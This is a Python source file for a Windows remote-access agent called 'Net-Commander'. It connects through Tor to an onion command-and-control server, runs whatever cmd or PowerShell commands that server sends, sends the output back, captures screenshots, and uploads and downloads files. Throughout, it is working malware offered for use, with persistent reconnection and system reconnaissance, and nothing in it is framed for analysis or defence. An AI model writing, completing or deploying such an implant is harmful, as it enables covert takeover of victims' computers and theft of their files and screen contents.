# win_client.py - Net-Commander Agent (Tor Onion Edition - FULLY WORKING 2025)
import socks                    # pip install pysocks
import socket
import os
import sys
import time
import json
import shutil
import platform
import subprocess

# ================= TOR PROXY SETUP (MUST BE FIRST) =================
PROXY_IP = "127.0.0.1"
PROXY_PORT = 9051       #It should be 9050 for standard Tor SOCKS5 proxy

socks.set_default_proxy(socks.SOCKS5, PROXY_IP, PROXY_PORT)
socket.socket = socks.socksocket
# ===================================================================

import socketio
import requests
from urllib3.util.retry import Retry
from requests.adapters import HTTPAdapter

# --- Optional Feature Imports ---
try:
    from PIL import ImageGrab
    HAS_SCREENSHOT = True
except ImportError:
    HAS_SCREENSHOT = False

try:
    import psutil
    HAS_PSUTIL = True
except ImportError:
    HAS_PSUTIL = False

try:
    import speedtest
    HAS_SPEEDTEST = True
except ImportError:
    HAS_SPEEDTEST = False

# ================= CONFIGURATION =================
SERVER_ONION = "your_server_onion_address.onion"
SERVER_URL = f"http://{SERVER_ONION}"
NAME = socket.gethostname()
current_directory = os.getcwd()

# Tor proxy for requests library
TOR_PROXIES = {
    'http':  f'socks5h://{PROXY_IP}:{PROXY_PORT}',
    'https': f'socks5h://{PROXY_IP}:{PROXY_PORT}'
}

# ================= REQUESTS SESSION WITH TOR + STRONG RETRY =================
session = requests.Session()
session.proxies.update(TOR_PROXIES)
session.headers.update({
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:129.0) Gecko/20100101 Firefox/129.0"
})

retry_strategy = Retry(
    total=15,
    backoff_factor=2,
    status_forcelist=[429, 500, 502, 503, 504],
    allowed_methods=["HEAD", "GET", "PUT", "DELETE", "OPTIONS", "TRACE", "POST"]
)
adapter = HTTPAdapter(max_retries=retry_strategy)
session.mount("http://", adapter)
session.mount("https://", adapter)

# ================= SOCKETIO CLIENT - THE FINAL FIX =================
sio = socketio.Client(
    reconnection=True,
    reconnection_attempts=0,
    reconnection_delay=5,
    reconnection_delay_max=20,
    request_timeout=120,
    http_session=session,           # ← هذا السطر هو السبب في حل مشكلة NameResolutionError
    logger=False,
    engineio_logger=False
)

CACHED_SPEED = {"down": 0.0, "up": 0.0, "ping": 0}

# ================= UTILITY FUNCTIONS =================
def get_size(bytes_val, suffix="B"):
    factor = 1024
    for unit in ["", "K", "M", "G", "T", "P"]:
        if bytes_val < factor:
            return f"{bytes_val:.2f}{unit}{suffix}"
        bytes_val /= factor

def upload_to_server(filename, delete_after=False):
    filepath = os.path.join(current_directory, filename)
    if not os.path.exists(filepath):
        return f"[Error] File not found: {filename}"
    try:
        with open(filepath, "rb") as f:
            requests.post(
                f"{SERVER_URL}/upload",
                files={"file": f},
                proxies=TOR_PROXIES,
                timeout=600
            )
        msg = f"[+] Uploaded: {filename}"
        if delete_after:
            os.remove(filepath)
            msg += " (deleted)"
        return msg
    except Exception as e:
        return f"[Error] Upload failed: {e}"

def download_from_server(filename):
    save_path = os.path.join(current_directory, filename)
    try:
        r = requests.get(f"{SERVER_URL}/download/{filename}", proxies=TOR_PROXIES, timeout=600)
        if r.status_code == 200:
            with open(save_path, "wb") as f:
                f.write(r.content)
            return f"[+] Downloaded: {save_path}"
        return f"[Error] Server returned {r.status_code}"
    except Exception as e:
        return f"[Error] Download failed: {e}"

def take_screenshot():
    if not HAS_SCREENSHOT:
        return "[Error] Pillow not installed (pip install pillow)"
    try:
        fname = f"scr_{NAME}_{int(time.time())}.png"
        ImageGrab.grab().save(fname)
        return upload_to_server(fname, delete_after=True)
    except Exception as e:
        return f"[Error] Screenshot failed: {e}"

def get_public_ip_info():
    try:
        r = requests.get("http://ip-api.com/json", timeout=20, proxies=TOR_PROXIES)
        return r.json() if r.status_code == 200 else None
    except:
        return None

def get_internet_speed():
    global CACHED_SPEED
    if not HAS_SPEEDTEST:
        return "\n[Speedtest] speedtest-cli not installed"
    try:
        st = speedtest.Speedtest()
        st.get_best_server()
        down = st.download() / 1_000_000
        up = st.upload() / 1_000_000
        ping = st.results.ping
        CACHED_SPEED = {"down": round(down, 2), "up": round(up, 2), "ping": ping}
        return f"\n[Speedtest via Tor]\nPing: {ping}ms\nDown: {down:.2f} Mbps\nUp: {up:.2f} Mbps"
    except Exception as e:
        return f"\n[Speedtest Error] {e}"

def get_json_stats():
    if not HAS_PSUTIL:
        return json.dumps({"error": "psutil missing"})
    try:
        ram = psutil.virtual_memory()
        cpu_freq = psutil.cpu_freq()
        stats = {
            "type": "json_stats",
            "cpu_count": psutil.cpu_count(),
            "cpu_load": psutil.cpu_percent(),
            "cpu_freq": round(cpu_freq.current, 0) if cpu_freq else 0,
            "ram_total": ram.total,
            "ram_used": ram.used,
            "ram_free": ram.available,
            "net_down": CACHED_SPEED["down"],
            "net_up": CACHED_SPEED["up"]
        }
        return json.dumps(stats)
    except Exception as e:
        return json.dumps({"error": str(e)})

def get_detailed_system_report():
    if not HAS_PSUTIL:
        return "[Error] psutil required"
    try:
        report = [f"\n{'='*20} SYSTEM INTEL - {NAME} {'='*20}"]
        uname = platform.uname()
        report.append(f"OS      : {uname.system} {uname.release} ({uname.version})")
        report.append(f"Arch    : {uname.machine}")
        report.append(f"Node    : {uname.node}")
        report.append(f"CPU     : {psutil.cpu_count(logical=False)} phys / {psutil.cpu_count()} log")
        ram = psutil.virtual_memory()
        report.append(f"RAM     : {get_size(ram.total)} total, {ram.percent}% used")
        report.append(f"Disk    : ")
        for part in psutil.disk_partitions(all=False):
            try:
                usage = shutil.disk_usage(part.mountpoint)
                report.append(f"  {part.device} → {get_size(usage.total)} (Free: {get_size(usage.free)})")
            except:
                pass
        local_ip = socket.gethostbyname(socket.gethostname())
        report.append(f"Local IP: {local_ip}")
        pub = get_public_ip_info()
        if pub and pub.get("status") == "success":
            report.append(f"Public  : {pub['query']} ({pub['country']}) [{pub['isp']}]")
        else:
            report.append("Public  : Hidden behind Tor")
        report.append("="*62)
        return "\n".join(report)
    except Exception as e:
        return f"[Error] {e}"

# ================= SOCKETIO EVENT HANDLERS =================
@sio.event
def connect():
    global current_directory
    current_directory = os.getcwd()
    sio.emit("register", {"name": NAME, "platform": platform.platform()})
    print(f"[+] Connected to Onion Server: {SERVER_URL}")
    print(f"[+] Client Online: {NAME}")

@sio.event
def connect_error(data):
    print(f"[!] Connection error: {data}")

@sio.event
def disconnect():
    print("[-] Disconnected from C2 server")

@sio.on("exec_cmd")
def exec_cmd(data):
    global current_directory
    cmd = data.get("cmd", "").strip().strip("\"'")
    shell_type = data.get("shell", "cmd")
    output = ""

    print(f"[*] Received command → {cmd}")

    if cmd == "#screenshot":
        output = take_screenshot()
    elif cmd == "#info":
        output = get_detailed_system_report()
    elif cmd == "#stats_json":
        output = get_json_stats()
    elif cmd == "#speedtest":
        output = get_internet_speed()
    elif cmd.startswith("#upload "):
        file = cmd[8:].strip()
        output = upload_to_server(file)
    elif cmd.startswith("#download "):
        file = cmd[10:].strip()
        output = download_from_server(file)
    elif cmd.lower().startswith("cd "):
        try:
            target = os.path.expanduser(cmd[3:].strip() or "~")
            new_dir = os.path.abspath(target)
            if os.path.isdir(new_dir):
                current_directory = new_dir
                output = f"[+] Directory changed → {current_directory}"
            else:
                output = "[Error] Directory not found"
        except Exception as e:
            output = f"[Error] {e}"
    else:
        try:
            shell_cmd = ["powershell", "-Command", cmd] if shell_type == "powershell" else ["cmd", "/c", cmd]
            result = subprocess.run(
                shell_cmd,
                cwd=current_directory,
                capture_output=True,
                text=True,
                timeout=300
            )
            output = result.stdout + result.stderr
        except Exception as e:
            output = f"[Error] Execution failed: {e}"

    if not output.strip():
        output = "[Done] No output"

    sio.emit("cmd_result", {
        "client": NAME,
        "output": output,
        "cwd": current_directory
    })

# ================= MAIN LOOP =================
def main():
    print("[*] Starting Net-Commander Agent")
    print(f"[*] Target C2: {SERVER_URL}")
    print(f"[*] Using Tor SOCKS5 Proxy: {PROXY_IP}:{PROXY_PORT}")
    print("[*] Waiting for connection...")

    while True:
        try:
            if not sio.connected:
                sio.connect(
                    SERVER_URL,
                    transports=["polling", "websocket"],
                    wait_timeout=120
                )
                sio.wait()
        except Exception as e:
            print(f"[!] Connection failed: {e}")
            print("[*] Retrying in 10 seconds...")
            time.sleep(10)

if __name__ == "__main__":
    main()